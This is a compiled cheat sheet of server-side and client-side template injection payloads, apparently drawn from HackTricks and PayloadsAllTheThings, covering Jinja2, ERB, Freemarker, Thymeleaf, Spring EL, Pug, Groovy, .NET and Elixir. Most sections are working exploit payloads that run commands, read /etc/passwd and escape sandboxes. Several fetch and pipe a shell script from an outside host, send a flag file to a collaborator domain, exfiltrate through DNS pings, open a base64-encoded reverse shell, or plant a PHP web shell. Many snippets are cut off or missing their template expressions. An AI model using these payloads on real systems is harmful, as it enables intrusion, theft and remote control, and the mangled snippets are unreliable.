# SSTI — Tips

187 tips, payloads and methodology notes.

## Sanitizer ordering and parser differentials

Do not test only the final HTML sink. Some applications escape template delimiters and then pass the result through an HTML sanitizer. If the sanitizer removes or restructures invalid markup, a mustache expression that was previously protected can become active before the frontend framework compiles the DOM. A 2024 Wiki.js advisory demonstrated this order-of-operations bug. An invalid element followed by a Vue expression survived the first escaping step. DOMPurify then removed the invalid markup and exposed the expression to Vue. Start with arithmetic and inspect both the response source and the live DOM:

```html
<xyzabcd>
```

If the live page renders `49`, confirm the same parser transition with a harmless callback before testing an execution payload in an authorized environment.

```html
<xyzabcd>
```

This is a useful general method for rich-text editors and Markdown previews. Try unknown tags, unclosed tags, misnested formatting, and a newline before the expression. Compare three states: the raw response, the sanitized DOM, and the DOM after the framework mounts. A difference between those states often reveals the exploitable boundary.

> Source: HackTricks

---

## Client Side Template Injection (CSTI) — Summary

It is like a [**Server Side Template Injection**](ssti-server-side-template-injection/index.html) but in the **client**. The **SSTI** can allow you to **execute code** on the remote server, the **CSTI** could allow you to **execute arbitrary JavaScript** code in the victim's browser. **Testing** for this vulnerability is very **similar** as in the case of **SSTI**, the interpreter expects **a template** and will execute it. For example, with a payload like ``, if the app is **vulnerable** you will see a `0`, and if not, you will see the original: `` Not every HTML injection into a frontend framework is automatically exploitable as CSTI. The important question is whether the framework will **compile/evaluate attacker-controlled template syntax** or whether you only reached a plain HTML sink. In practice, first confirm the framework, then confirm the **exact sink**.

> Source: HackTricks

---

## Tooling

If the target uses AngularJS heavily, [**ACSTIS / angularjs-csti-scanner**](https://github.com/tijme/angularjs-csti-scanner) can help with **crawling**, **version-aware payload selection**, and optional **payload verification** to reduce false positives. For manual testing, Burp's current Web Security Academy CSTI labs and XSS cheat sheet remain useful to quickly pivot from a basic `` confirmation to framework-specific payloads.

> Source: HackTricks

---

## .Net Bypassing restrictions

The .NET Reflection mechanisms can be used to bypass blacklisting or classes not being present in the assembly. DLL's can be loaded at runtime with methods and properties accessible from basic objects. Dll's can be loaded with: - `{"a".GetType().Assembly.GetType("System.Reflection.Assembly").GetMethod("LoadFile").Invoke(null, "/path/to/System.Diagnostics.Process.dll".Split("?"))}` - from filesystem. - `{"a".GetType().Assembly.GetType("System.Reflection.Assembly").GetMethod("Load", [typeof(byte[])]).Invoke(null, [Convert.FromBase64String("Base64EncodedDll")])}` - directly from request. Full command execution:

```
{"a".GetType().Assembly.GetType("System.Reflection.Assembly").GetMethod("LoadFile").Invoke(null, "/path/to/System.Diagnostics.Process.dll".Split("?")).GetType("System.Diagnostics.Process").GetMethods().GetValue(0).Invoke(null, "/bin/bash,-c ""whoami""".Split(","))}
```

**More Information** - [https://efigo.pl/en/blog/cve-2024-9150/](https://efigo.pl/en/blog/cve-2024-9150/)

> Source: HackTricks

---

## ERB (Ruby)

- ` = ` - `${7*7} = ${7*7}` - `<%= 7*7 %> = 49` - `<%= foobar %> = Error`

```python
<%= system("whoami") %> #Execute code <%= Dir.entries('/') %> #List folder <%= File.open('/etc/passwd').read %> #Read file <%= system('cat /etc/passwd') %> <%= `ls /` %> <%= IO.popen('ls /').readlines() %> <% require 'open3' %><% @a,@b,@c,@d=Open3.popen3('whoami') %><%= @b.readline()%> <% require 'open4' %><% @a,@b,@c,@d=Open4.popen4('whoami') %><%= @c.readline()%>
```

**More information** - See the [Ruby SSTI payload collection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#ruby) for additional ERB payload variants.

> Source: HackTricks

---

## Elixir / Phoenix LiveView HEEx expression injection

Treat exposed Phoenix LiveView Storybooks, component explorers, playgrounds, and debug interfaces as server-side attack surfaces even when the ordinary HTTP page looks static. Fetch the LiveView page, inspect `/live/websocket` traffic, and trace attacker-controlled values from `handle_event/3` through conversion/rendering helpers to sinks such as `EEx.compile_string/2` and `Code.eval_quoted_with_env/3`. In the Phoenix Storybook case, the exploitable flow was `psb-assign` → `handle_set_variation_assign/3` → binary attribute storage → generated HEEx → compilation → evaluation. A dangerous renderer builds component source by interpolating an untrusted binary between quotes, then compiles and evaluates the resulting HEEx. HTML escaping performed after compilation cannot protect this earlier data-to-code boundary.

```elixir
{name, val} when is_binary(val) -> ~s|#{name}="#{val}"| quoted = EEx.compile_string(heex, engine: Phoenix.LiveView.TagEngine, tag_handler: Phoenix.LiveView.HTMLEngine ) Code.eval_quoted_with_env(quoted, [assigns: %{}], env)
```

For a generated fragment such as `<.button type="ATTACKER_VALUE" />`, the quote-breakout shape `foo" pwned={EXPRESSION} a="` closes the …

> Source: HackTricks

---

## Groovy (Java)

The following Security Manager bypasses were taken from this [**writeup**](https://security.humanativaspa.it/groovy-template-engine-exploitation-notes-from-a-real-case-scenario/). ```java //Basic Payload import groovy.*; @groovy.transform.ASTTest(value={ cmd = "ping cq6qwx76mos92gp9eo7746dmgdm5au.burpcollaborator.net " assert java.lang.Runtime.getRuntime().exec(cmd.split(" ")) }) def x //Payload to get output import groovy.*; @groovy.transform.ASTTest(value={ cmd = "whoami"; out = new java.util.Scanner(java.lang.Runtime.getRuntime().exec(cmd.split(" ")).getInputStream()).useDelimiter("\\A").next() cmd2 = "ping " + out.replaceAll("[^a-zA-Z0-9]","") + ".cq6qwx76mos92gp9eo7746dmgdm5au.burpcollaborator.net"; java.lang.Runtime.getRuntime().exec(cmd2.split(" ")) }) def x //Other payloads new groovy.lang.GroovyClassLoader().parseClass("@groovy.transform.ASTTest(value={assert java.lang.Runtime.getRuntime().exec(\"calc.exe\")})def x") this.evaluate(new String(java.util.Base64.getDecoder().decode("QGdyb292eS50cmFuc2Zvcm0uQVNUVGVzdCh2YWx1ZT17YXNzZXJ0IGphdmEubGFuZy5SdW50aW1lLmdldFJ1bnRpbWUoKS5leGVjKCJpZCIpfSlkZWYgeA=="))) this.evaluate(new String(new byte[]{64, 103, 114, 111, 111, 118, 121, …
```

> Source: HackTricks

---

## Handlebars (NodeJS)

Path Traversal (more info [here](https://blog.shoebpatel.com/2021/01/23/The-Secret-Parameter-LFR-and-Potential-RCE-in-NodeJS-Apps/)). ```bash curl -X 'POST' -H 'Content-Type: application/json' --data-binary $'{\"profile\":{"layout\": \"./../routes/index.js\"}}' 'http://ctf.shoebpatel.com:9090/' ``` - \= Error - ${7\*7} = ${7\*7} - Nothing ```javaURLencoded: …
```

> Source: HackTricks

---

## Hubspot - HuBL (Java)

- `{% %}` statement delimiters - `` expression delimiters - `{# #}` comment delimiters - `` - com.hubspot.content.hubl.context.TemplateContextRequest@23548206 - `` - "A" - `` - "ab" - `` - java.lang.String - `` - class com.hubspot.content.hubl.context.TemplateContextRequest - `` - public boolean com.hubspot.content.hubl.context.TemplateContextRequest.isDebug() Search for "com.hubspot.content.hubl.context.TemplateContextRequest" and discovered the [Jinjava project on Github](https://github.com/HubSpot/jinjava/). ```java //output: False //Using string 'a' to get an instance of class sun.misc.Launcher //output: sun.misc.Launcher@715537d4 //It is also possible to get a new object of the Jinjava class //output: com.hubspot.jinjava.JinjavaConfig@78a56797 //It was also possible to call methods on the created object by combining the {% raw %} {% %} and blocks {% set ji='a'.getClass().forName('com.hubspot.jinjava.Jinjava').newInstance().newInterpreter() %} {% endraw %} ')}} //Here, I created a variable 'ji' with new instance of com.hubspot.jinjava.Jinjava class and obtained reference to the newInterpreter method. In the next block, I called the render method on 'ji' with expression . // …
```

> Source: HackTricks

---

## Java

**Java - Basic injection**

```java
${7*7} $ ${class.getClassLoader()} ${class.getResource("").getPath()} ${class.getResource("../../../../../index.htm").getContent()} // if ${...} doesn't work try #{...}, *{...}, @{...} or ~{...}.
```

**Java - Retrieve the system’s environment variables**

```java
${T(java.lang.System).getenv()}
```

**Java - Retrieve /etc/passwd**

```java
${T(java.lang.Runtime).getRuntime().exec('cat etc/passwd')} ${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(99).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(32)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(101)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(99)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(112)).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(119)).concat(T(java.lang.Character).toString(100))).getInputStream())}
```

> Source: HackTricks

---

## Jinja2 (Python)

[Official website](http://jinja.pocoo.org) > Jinja2 is a full featured template engine for Python. It has full unicode support, an optional integrated sandboxed execution environment, widely used and BSD licensed. - ` = Error` - `${7*7} = ${7*7}` - ` Nothing` - `[[5*5]]` - ` = 7777777` - `` - `` - `` - `` - ``

```python
{% raw %} {% debug %} {% endraw %} [[5*5]] would result in 7777777
```

**Jinja2 - Template format**

```python
{% raw %} {% extends "layout.html" %} {% block body %} <ul> {% for user in users %} <li><a href=""></a></li> {% endfor %} </ul> {% endblock %} {% endraw %}
```

[**RCE that does not depend on**](https://podalirius.net/en/articles/python-vulnerabilities-code-execution-in-jinja-templates/) `__builtins__`:

```
pythonpen('id').read() }} # Or in the shotest versions:
```

**More details about how to abuse Jinja**: Other payloads in [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jinja2](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jinja2)

> Source: HackTricks

---

## JsRender (NodeJS)

| **Template** | **Description** | | ------------ | --------------------------------------- | | | Evaluate and render output | | | Evaluate and render HTML encoded output | | | Comment | | and | Allow code (disabled by default) | - \= 49 **Client Side**

```python
{{:%22test%22.toString.constructor.call({},%22alert(%27xss%27)%22)()}}
```

**Server Side**

```bash
{{:"pwnd".toString.constructor.call({},"return global.process.mainModule.constructor._load('child_process').execSync('cat /etc/passwd').toString()")()}}
```

**More information** - [https://appcheck-ng.com/template-injection-jsrender-jsviews/](https://appcheck-ng.com/template-injection-jsrender-jsviews/)

> Source: HackTricks

---

## Pebble (Java)

- `` Old version of Pebble ( < version 3.0.9):

```java

```

New version of Pebble :

```java
{% raw %} {% set cmd = 'id' %} {% endraw %} {% set bytes = (1).TYPE .forName('java.lang.Runtime') .methods[6] .invoke(null,null) .exec(cmd) .inputStream .readAllBytes() %}
```

> Source: HackTricks

---

## PugJs (NodeJS)

- `#{7*7} = 49` - `#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").exec('touch /tmp/pwned.txt')}()}` - `#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").exec('curl 10.10.14.3:8001/s.sh | bash')}()}` **Example server side render**

```javascript
var pugjs = require("pug") home = pugjs.render(injected_page)
```

**More information** - [https://licenciaparahackear.github.io/en/posts/bypassing-a-restrictive-js-sandbox/](https://licenciaparahackear.github.io/en/posts/bypassing-a-restrictive-js-sandbox/)

> Source: HackTricks

---

## SSTI in GO

In Go's template engine, confirmation of its usage can be done with specific payloads: - ``: Reveals the data structure input. For instance, if an object with a `Password` attribute is passed, `` could expose it. - ``: Expected to display the string "ssti". - ``, ``: These payloads should return "ssti" without appending "html" or "js". Further directives can be explored in the Go documentation [here](https://golang.org/pkg/text/template). <figure><img src="../../images/image (8).png" alt="" width="375"><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rWpWndkQ7R6FycrgZm4h2A.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rWpWndkQ7R6FycrgZm4h2A.jpeg</a></figcaption></figure> **XSS Exploitation** With the `text/template` package, XSS can be straightforward by inserting the payload directly. Contrastingly, the `html/template` package encodes the response to prevent this (e.g., `` results in `&lt;script&gt;alert(1)&lt;/script&gt;`). Nonetheless, template definition and invocation in Go can bypass this encoding: \alert(1)\ \ vbnet Copy code **RCE Exploitation** RCE exploitation differs significantly between `html/template` and `text/template`. …

> Source: HackTricks

---

## Spring Framework (Java)

```java *{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())} ``` **Bypass filters** Multiple variable expressions can be used, if `${...}` doesn't work try `#{...}`, `*{...}`, `@{...}` or `~{...}`. - Read `/etc/passwd` ```java ${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(99).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(32)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(101)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(99)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(112)).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(119)).concat(T(java.lang.Character).toString(100))).getInputStream())} ``` - Custom Script for payload generation ```python #!/usr/bin/python3 ## Written By Zeyad Abulaban (zAbuQasem) # Usage: python3 gen.py "id" from sys …
```

> Source: HackTricks

---

## Thymeleaf

In Thymeleaf, a common test for SSTI vulnerabilities is the expression `${7*7}`, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: - SpringEL:

```java
${T(java.lang.Runtime).getRuntime().exec('calc')}
```

- OGNL:

```java
${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")}
```

Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like `[[...]]` or `[(...)]`. Thus, a simple SSTI test payload might look like `[[${7*7}]]`. However, the likelihood of this payload working is generally low. Thymeleaf's default configuration doesn't support dynamic template generation; templates must be predefined. Developers would need to implement their own `TemplateResolver` to create templates from strings on-the-fly, which is uncommon. Thymeleaf also offers _expression preprocessing_, where expressions within double underscores (`__...__`) are preprocessed. This feature can be utilized in the construction of expressions, as demonstrated in Thymeleaf's documentation:

```java
#{selection.__${sel.code}__}
```

…

> Source: HackTricks

---

## Twig (PHP)

- ` = 49` - `${7*7} = ${7*7}` - ` = 49` - ` = Error` - ` Nothing`

```python
#Get Info #(Ref. to current application) #File read ""@ #Exec code #Hide warnings and errors for automatic exploitation
```

**Twig - Template format**

```php
$output = $twig > render ( 'Dear' . $_GET['custom_greeting'], array("first_name" => $user.first_name) ); $output = $twig > render ( "Dear {first_name}", array("first_name" => $user.first_name) );
```

**More information**

> Source: HackTricks

---

## [Template Injection Table](https://github.com/Hackmanit/template-injection-table)

… an interactive table containing the most efficient template injection polyglots along with the expected responses of the 44 most important template engines.

> Source: HackTricks

---

## Detection

To detect Server-Side Template Injection (SSTI), initially, **fuzzing the template** is a straightforward approach. This involves injecting a sequence of special characters (**`$%\`**) into the template and analyzing the differences in the server's response to regular data versus this special payload. Vulnerability indicators include: - Thrown errors, revealing the vulnerability and potentially the template engine. - Absence of the payload in the reflection, or parts of it missing, implying the server processes it differently than regular data. - **Plaintext Context**: Distinguish from XSS by checking if the server evaluates template expressions (e.g., ``, `${7*7}`). - **Code Context**: Confirm vulnerability by altering input parameters. For instance, changing `greeting` in `http://vulnerable-website.com/?greeting=data.username` to see if the server's output is dynamic or fixed, like in `greeting=data.username}}hello` returning the username.

> Source: HackTricks

---

## Identification Phase

Identifying the template engine involves analyzing error messages or manually testing various language-specific payloads. Common payloads causing errors include `${7/0}`, ``, and `<%= 7/0 %>`. Observing the server's response to mathematical operations helps pinpoint the specific template engine.

> Source: HackTricks

---

## Basic Example

(You can find another interesting tutorial about EL in [https://pentest-tools.com/?utm_term=jul2024&utm_medium=link&utm_source=hacktricks&utm_campaign=sponsblog/exploiting-ognl-injection-in-apache-struts/](https://pentest-tools.com/?utm_term=jul2024&utm_medium=link&utm_source=hacktricks&utm_campaign=sponsblog/exploiting-ognl-injection-in-apache-struts/)) Download from the [**Maven**](https://mvnrepository.com) repository the jar files: - `commons-lang3-3.9.jar` - `spring-core-5.2.1.RELEASE.jar` - `commons-logging-1.2.jar` - `spring-expression-5.2.1.RELEASE.jar` And create a the following `Main.java` file: ```java import org.springframework.expression.Expression; import org.springframework.expression.ExpressionParser; import org.springframework.expression.spel.standard.SpelExpressionParser; public class Main { public static ExpressionParser PARSER; public static void main(String[] args) throws Exception { PARSER = new SpelExpressionParser(); System.out.println("Enter a String to evaluate:"); java.io.BufferedReader stdin = new java.io.BufferedReader(new java.io.InputStreamReader(System.in)); String input = stdin.readLine(); Expression exp = PARSER.parseExpression(input); String …
```

> Source: HackTricks

---

## Bsic Info

Expression Language (EL) is integral in JavaEE for bridging the presentation layer (e.g., web pages) and application logic (e.g., managed beans), enabling their interaction. It's predominantly used in: - **JavaServer Faces (JSF)**: For binding UI components to backend data/actions. - **JavaServer Pages (JSP)**: For data access and manipulation within JSP pages. - **Contexts and Dependency Injection for Java EE (CDI)**: For facilitating web layer interaction with managed beans. **Usage Contexts**: - **Spring Framework**: Applied in various modules like Security and Data. - **General Use**: Through SpEL API by developers in JVM-based languages like Java, Kotlin, and Scala. EL's is present in JavaEE technologies, standalone environments, and recognizable through `.jsp` or `.jsf` file extensions, stack errors, and terms like "Servlet" in headers. However, its features and the use of certain characters can be version-dependent. > [!TIP] > Depending on the **EL version** some **features** might be **On** or **Off** and usually some **characters** may be **disallowed**.

> Source: HackTricks

---

## Basic actions

```bash
#Basic string operations examples {"a".toString()} [a] {"dfd".replace("d","x")} [xfx] #Access to the String class {"".getClass()} [class java.lang.String] #Access ro the String class bypassing "getClass" #{""["class"]} #Access to arbitrary class {"".getClass().forName("java.util.Date")} [class java.util.Date] #List methods of a class {"".getClass().forName("java.util.Date").getMethods()[0].toString()} [public boolean java.util.Date.equals(java.lang.Object)]
```

> Source: HackTricks

---

## Detection

- Burp detection

```bash
gk6q${"zkz".toString().replace("k", "x")}doap2 #The value returned was "igk6qzxzdoap2", indicating of the execution of the expression.
```

- J2EE detection

```bash
#J2EEScan Detection vector (substitute the content of the response body with the content of the "INJPARAM" parameter concatenated with a sum of integer): https://www.example.url/?vulnerableParameter=PRE-${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23parameters.INJPARAM[0])%2c%23kzxs.print(new%20java.lang.Integer(829%2b9))%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}-POST&INJPARAM=HOOK_VAL
```

- Sleep 10 secs

```bash
#Blind detection vector (sleep during 10 seconds) https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40java.lang.Thread%40sleep(10000)%2c1%3f%23xx%3a%23request.toString}
```

> Source: HackTricks

---

## Authorization bypass example

```bash
${pageContext.request.getSession().setAttribute("admin", true)}
```

The application can also use custom variables like:

```bash
${user} ${password} ${employee.FirstName}
```

> Source: HackTricks

---

## RCE

- Basic RCE **explanation** ```bash #Check the method getRuntime is there {"".getClass().forName("java.lang.Runtime").getMethods()[6].toString()} [public static java.lang.Runtime java.lang.Runtime.getRuntime()] #Execute command (you won't see the command output in the console) {"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")} [Process[pid=10892, exitValue=0]] #Execute command bypassing "getClass" #{""["class"].forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl <instance>.burpcollaborator.net")} # With HTMl entities injection inside the template <a th:href="${''.getClass().forName('java.lang.Runtime').getRuntime().exec('curl -d @/flag.txt burpcollab.com')}" th:title='pepito'> ``` - RCE **linux** ```bash …
```

> Source: HackTricks

---

## **Jinja Injection**

First of all, in a Jinja injection you need to **find a way to escape from the sandbox** and recover access the regular python execution flow. To do so, you need to **abuse objects** that are **from** the **non-sandboxed environment but are accessible from the sandbox**.

> Source: HackTricks

---

## Accessing Global Objects

For example, in the code `render_template("hello.html", username=username, email=email)` the objects username and email **come from the non-sanboxed python env** and will be **accessible** inside the **sandboxed env.**\ Moreover, there are other objects that will be **always accessible from the sandboxed env**, these are:

```
[] '' () dict config request
```

> Source: HackTricks

---

## Common bypasses

These bypass will allow us to **access** the **attributes** of the objects **without using some chars**.\ Some of these bypasses appeared in the preceding examples; the following list summarizes them: ```bash # Without quotes, _, [, ] ## Basic ones request.__class__ request["__class__"] request['\x5f\x5fclass\x5f\x5f'] request|attr("__class__") request|attr(["_"*2, "class", "_"*2]|join) # Join trick ## Using request object options request|attr(request.headers.c) #Send a header like "c: __class__" (any trick using get params can be used with headers also) request|attr(request.args.c) #Send a param like "?c=__class__ request|attr(request.query_string[2:16].decode() #Send a param like "?c=__class__ request|attr([request.args.usc*2,request.args.class,request.args.usc*2]|join) # Join list to string http://localhost:5000/?c=&f=%s%sclass%s%s&a=_ #Formatting the string from get params ## Lists without "[" and "]" http://localhost:5000/?c=&l=a&a=_&a=_&a=class&a=_&a=_ # Using with {% raw %} {% with a = request["application"]["\x5f\x5fglobals\x5f\x5f"]["\x5f\x5fbuiltins\x5f\x5f"]["\x5f\x5fimport\x5f\x5f"]("os")["popen"]("echo -n YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC40LzkwMDEgMD4mMQ== | …
```

> Source: HackTricks

---

## Payloads with `{% ... %}`

Sometimes `` is blocked, sanitized or the injection lands inside a statement-friendly context. In those cases you can still abuse Jinja statement tags such as `{% with %}`, `{% if %}`, `{% for %}`, `{% set %}` and, in newer versions, `{% print %}` to execute code, leak data through the block body, or trigger blind side effects. ```python {% raw %} # Simple statement-tag primitives {% print(1) %} {% if 7*7 == 49 %}OK{% endif %} {% if 7*7 == 50 %}BAD{% else %}ELSE{% endif %} {% set x = 7*7 %} {% for i in range(3) %}{% endfor %} {% with a = ''.__class__ %}{% endwith %} {% print(''.__class__.__mro__[1]) %} {% with x = ''.__class__.__mro__[1].__subclasses__()|length %}{% endwith %} # Flask-like contexts: use already reachable globals/functions {% with a = config.__class__.from_envvar.__globals__.__builtins__.__import__("os").popen("id").read() %}{% endwith %} {% if config.__class__.from_envvar.__globals__.__builtins__.__import__("os").popen("id").read().startswith("uid=") %}yes{% endif %} # Bare Jinja2 Template(...) contexts may not have `config` or `request`, # but built-in globals such as `lipsum`, `cycler`, `joiner`, and `namespace` # are often still available. {% print(lipsum) %} …
```

> Source: HackTricks

---

## RCE Escaping

**Having recovered** `<class 'object'>` and called `__subclasses__` we can now use those classes to read and write files and exec code. The call to `__subclasses__` has given us the opportunity to **access hundreds of new functions**, we will be happy just by accessing the **file class** to **read/write files** or any class with access to a class that **allows to execute commands** (like `os`). **Read/Write remote file** ```python # ''.__class__.__mro__[1].__subclasses__()[40] = File class ``` **RCE** ```python # The class 396 is the class <class 'subprocess.Popen'> # Without '' a[' data-3='__globals__' data-4='][' data-5='__builtins__' data-6='__import__' data-7='](' data-8='os' data-9='popen' data-10='](' data-11='id' data-12='read' data-13=']() == ' data-14='chiv'> a # Calling os.popen without guessing the index of the class {% raw %} {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{%endif%}{% endfor %} {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("python3 -c 'import …
```

> Source: HackTricks

---

## Recovering \<class 'object'>

Then, from these objects we need to get to the class: **`<class 'object'>`** in order to try to **recover** defined **classes**. This is because from this object we can call the **`__subclasses__`** method and **access all the classes from the non-sandboxed** python env. In order to access that **object class**, you need to **access a class object** and then access either **`__base__`**, **`__mro__()[-1]`** or `.`**`mro()[-1]`**. And then, **after** reaching this **object class** we **call** **`__subclasses__()`**. Check these examples: ```python # To access a class object [].__class__ ''.__class__ ()["__class__"] # You can also access attributes like this request["__class__"] config.__class__ dict #It's already a class # From a class to access the class "object". ## "dict" used as example from the previous list: dict.__base__ dict["__base__"] dict.mro()[-1] dict.__mro__[-1] (dict|attr("__mro__"))[-1] (dict|attr("\x5f\x5fmro\x5f\x5f"))[-1] # From the "object" class call __subclasses__() {% raw %} {% with a = dict.mro()[-1].__subclasses__() %} {% endwith %}__.__subclasses__() }} {% raw %} {% with a = dict.mro()[-1].__subclasses__() %} {% endwith %} # Other examples using these ways …
```

> Source: HackTricks

---

## **Lab**

```python
from flask import Flask, request, render_template_string app = Flask(__name__) @app.route("/") def home(): if request.args.get('c'): return render_template_string(request.args.get('c')) else: return "Hello, send something inside the param 'c'!" if __name__ == "__main__": app.run()
```

> Source: HackTricks

---

## **Debug Statement**

If the Debug Extension is enabled, a `debug` tag will be available to dump the current context as well as the available filters and tests. This is useful to see what’s available to use in the template without setting up a debugger.

```python
<pre> {% raw %} {% debug %} {% endraw %} </pre>
```

Source: [https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement](https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement)

> Source: HackTricks

---

## **Dump all config variables**

```python
#In these object you can find all the configured env variables {% raw %} {% for key, value in config.items() %} <dt></dt> <dd></dd> {% endfor %} {% endraw %}
```

> Source: HackTricks

---

## Jinja Injection without **\<class 'object'>**

From the [**global objects**](jinja2-ssti.md#accessing-global-objects) there is another way to get to **RCE without using that class.**\ If you manage to get to any **function** from those globals objects, you will be able to access **`__globals__.__builtins__`** and from there the **RCE** is very **simple**. You can **find functions** from the objects **`request`**, **`config`** and any **other** interesting **global object** you have access to with: ```bash - application - _load_form_data - on_json_loading_failed - __init__ - from_envvar - from_pyfile - from_object - from_file - from_json - from_mapping - get_namespace - __repr__ # You can iterate through children objects to find more ``` Once you have found some functions you can recover the builtins with: ```python # Read file # RCE.from_envvar["__globals__"]["__builtins__"]["__import__"]("os").popen("ls").read() }} {% raw %} {% with a = request["application"]["\x5f\x5fglobals\x5f\x5f"]["\x5f\x5fbuiltins\x5f\x5f"]["\x5f\x5fimport\x5f\x5f"]("os")["popen"]("ls")["read"]() %} {% endwith %} {% endraw %} ## Extra ## The global from config have a access to a function called import_string ## with this function you don't need to …
```

> Source: HackTricks

---

## Ssti

={5*5} 2. got server error > analyze > disclosed info -- try in signup fields and url parameters and notice when sending reset pass emails, etc. ${7*7} <%= 7*7 %> ${7*7} <%= 7*7 %> Polyglot: $%\ --------------------------------------------------------------------FreeMarker (Java): ${7*7} = 49 <#assign command="freemarker.template.utility.Execute"?new()> ${ command("cat /etc/passwd") } (Java): ${7*7} $ ${class.getClassLoader()} ${class.getResource("").getPath()} ${class.getResource("../../../../../index.htm").getContent()} ${T(java.lang.System).getenv()} ${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")} Twig (PHP): ""@ Smarty (PHP): {$smarty.version} {php}echo `id`;{/php} {Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())} --------------------------------------------------------------------Handlebars (NodeJS): wrtz --------------------------------------------------------------------Velocity: #set($str=$class.inspect("java.lang.String").type) #set($chr=$class.inspect("java.lang.Character").type) …

---

## Ssti

… de: #{root.process.mainModule.require('child_process').spawnSync('cat', ['/etc/passwd']).stdout} Razor (.Net): @(1+2) @{// C# code} $ <%= 3 * 3 %> <#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id") } {% for key, value in config.iteritems() %}: {% endfor %} ${alert(document.domain)} "<%=7 * 7 %>"@example.com

---

## Server Side Template Injection - ASP.NET

> Server-Side Template Injection (SSTI) is a class of vulnerabilities where an attacker can inject malicious input into a server-side template, causing the template engine to execute arbitrary code on the server. In the context of ASP.NET, SSTI can occur if user input is directly embedded into a template (such as Razor, ASPX, or other templating engines) without proper sanitization.

> Source: PayloadAllTheThings

---

## Server Side Template Injection - Elixir

> Server-Side Template Injection (SSTI) is a vulnerability that arises when an attacker can inject malicious code into a server-side template, causing the server to execute arbitrary commands. In Elixir, SSTI can occur when using templating engines like EEx (Embedded Elixir), especially when user input is incorporated into templates without proper sanitization or validation.

> Source: PayloadAllTheThings

---

## EEx - Remote Command execution

```erlang
<%= elem(System.shell("id"), 0) %> # Rendered RCE <%= [1, 2][elem(System.shell("id"), 0)] %> # Error-Based RCE <%= 1/((elem(System.shell("id"), 1) == 0)&&1||0) %> # Boolean-Based RCE <%= elem(System.shell("id && sleep 5"), 0) %> # Time-Based RCE
```

> Source: PayloadAllTheThings

---

## Universal Payloads

Generic code injection payloads work for many Elixir-based template engines, such as EEx, LEEx and HEEx. By default, only EEx can render templates from string, but it is possible to use LEEx and HEEx as replacement engines for EEx. To use these payloads, wrap them in the appropriate tag.

```erlang
elem(System.shell("id"), 0) # Rendered RCE [1, 2][elem(System.shell("id"), 0)] # Error-Based RCE 1/((elem(System.shell("id"), 1) == 0)&&1||0) # Boolean-Based RCE elem(System.shell("id && sleep 5"), 0) # Time-Based RCE
```

> Source: PayloadAllTheThings

---

## Server Side Template Injection - Java

> Server-Side Template Injection (SSTI) is a security vulnerability that occurs when user input is embedded into server-side templates in an unsafe manner, allowing attackers to inject and execute arbitrary code. In Java, SSTI can be particularly dangerous due to the power and flexibility of Java-based templating engines such as JSP (JavaServer Pages), Thymeleaf, and FreeMarker.

> Source: PayloadAllTheThings

---

## Freemarker - Code Execution

```js
<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")} [#assign ex = 'freemarker.template.utility.Execute'?new()]${ ex('id')} ${"freemarker.template.utility.Execute"?new()("id")} #{"freemarker.template.utility.Execute"?new()("id")} [="freemarker.template.utility.Execute"?new()("id")] ${("xx"+("freemarker.template.utility.Execute"?new()("id")))?new()} // Error-Based RCE ${1/((freemarker.template.utility.Execute"?new()(" … && echo UniqueString")?chop_linebreak?ends_with("UniqueString"))?string('1','0')?eval)} // Boolean-Based RCE ${"freemarker.template.utility.Execute"?new()("id && sleep 5")} // Time-Based RCE
```

